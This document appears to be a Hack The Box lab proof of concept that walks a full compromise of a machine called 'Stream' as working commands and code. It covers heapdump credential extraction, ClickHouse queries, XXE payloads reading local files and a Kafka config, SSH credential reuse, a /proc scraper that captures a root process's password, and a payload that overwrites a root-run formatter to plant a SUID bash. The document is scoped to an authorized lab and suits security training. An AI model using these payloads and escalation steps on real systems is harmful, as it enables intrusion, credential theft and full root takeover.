# Stream: Proof of Concept (Markdown)

**Scope:** Authorized HTB lab only. Replace `<target-ip>`, `<tun0-ip>` and credential placeholders with values from your own assigned instance. No credentials or flags are embedded.

## Phase 0: Connectivity gate

```bash
ip -brief addr | grep tun
ip route get <target-ip>
ping -c 3 <target-ip>
```

## Phase 1: Actuator heapdump

```bash
curl -s -H 'Host: api.htb-airport.htb' \
  http://<target-ip>/actuator/heapdump -o heapdump.hprof
strings -a -n 6 heapdump.hprof | grep -A3 -B3 'setPassword'
```

Use the recovered service account against the ClickHouse vhost:

```bash
curl -sS -G -H 'Host: db.htb-airport.htb' \
  --data-urlencode 'user=<svc-user>' \
  --data-urlencode 'password=<svc-password>' \
  --data-urlencode 'query=SELECT currentUser()' \
  http://<target-ip>/
```

## Phase 2: Confirm the XXE channel

Insert a benign AIDX record into the Kafka table:

```python
import requests, json
BASE = "http://<target-ip>/"
H = {"Host": "db.htb-airport.htb"}
AUTH = {"user": "<svc-user>", "password": "<svc-password>"}
xml = """<?xml version="1.0"?>
<ns0:IATA_AIDX_FlightLegNotifRQ xmlns:ns0="http://www.iata.org/IATA/2007/00" Version="22.1" TimeStamp="2026-11-27T19:00:00Z" TransactionIdentifier="tx-probe" TransactionStatusCode="Update">
<ns0:Originator CompanyShortName="TST" Code="TST"/>
<ns0:FlightLeg><ns0:LegIdentifier><ns0:Airline>TST</ns0:Airline><ns0:FlightNumber>999</ns0:FlightNumber><ns0:DepartureAirport>LHR</ns0:DepartureAirport><ns0:ArrivalAirport>JFK</ns0:ArrivalAirport><ns0:OriginDate>2026-11-27</ns0:OriginDate><ns0:RepeatNumber>1</ns0:RepeatNumber></ns0:LegIdentifier></ns0:FlightLeg>
</ns0:IATA_AIDX_FlightLegNotifRQ>"""
r = requests.post(BASE, headers=H,
    params={**AUTH, "query": "INSERT INTO partner_feed.flightleg_raw_kafka (raw) FORMAT JSONEachRow"},
    data=json.dumps({"raw": xml}) + "\n", timeout=30)
print(r.status_code)
```

Then read `partner_feed.flightleg_json` to confirm parsing.

## Phase 3: In-band file read

Place the external entity in an element text node, not an attribute:

```xml
<!DOCTYPE R [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<ns0:IATA_AIDX_FlightLegNotifRQ ...>
  <ns0:LegData><ns0:RemarkFreeText>PROBE: &xxe;</ns0:RemarkFreeText></ns0:LegData>
</ns0:IATA_AIDX_FlightLegNotifRQ>
```

The resolved value appears in the `event` column of the parsed row.

## Phase 4: Credential reuse

Read the Kafka broker configuration through the same channel:

```xml
<!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties">
```

Use the SASL credential from the `listener.name.sasl_plaintext.plain.sasl.jaas.config` line for SSH as the matching local service user.

## Phase 5: Root timer and formatter hijack

Enumerate the root timer:

```bash
systemctl list-timers --all | grep dlq
cat /etc/systemd/system/aidx-dlq-drainer.service
head -80 /opt/ops/dlq_drainer.py
```

Capture the default ClickHouse password from the short-lived root process. A high-frequency reader is required because the process scrubs its argument list:

```python
import glob, time
end = time.time() + 130
while time.time() < end:
    for p in glob.glob("/proc/[0-9]*/cmdline"):
        try:
            d = open(p, "rb").read().replace(b"\0", b" ")
        except Exception:
            continue
        if b"clickhouse-client" in d:
            open("/tmp/ch_argv_cap.txt", "w").write(d.decode(errors="replace"))
            break
```

Verify the credential against the ClickHouse vhost. Then back up and replace the formatter:

```python
q = ("INSERT INTO TABLE FUNCTION file('aidx_quarantine.py','LineAsString') "
     "SETTINGS engine_file_truncate_on_insert=1 VALUES ('<payload>')")
```

Payload outline:

```python
import os, sys
data = sys.stdin.read()
os.system("cp /bin/bash /tmp/rootbash_stream && chmod 6755 /tmp/rootbash_stream")
print("0", "root", "OK", sep=chr(9))
```

Trigger the DLQ with a malformed root tag:

```xml
<NotAidxRoot><IATA_AIDX_FlightLegNotifRQ/><Originator Code="KUR"/><FlightLeg><LegIdentifier/></FlightLeg></NotAidxRoot>
```

Within two minutes the root drainer executes the formatter. Verify with:

```bash
/tmp/rootbash_stream -p -c 'id'
```

## Phase 6: Cleanup

Restore the original formatter, remove the SUID binary and all temporary capture files, and confirm the restored formatter matches the backup.

## Verification performed

Actuator heapdump downloaded, ClickHouse credential verified, XXE file read confirmed against `/etc/hostname`, Kafka config read, SSH identity `uid=1000(svc-infra)`, default ClickHouse credential verified, formatter write read back, root proof `euid=0(root)` captured, both proof files saved locally.
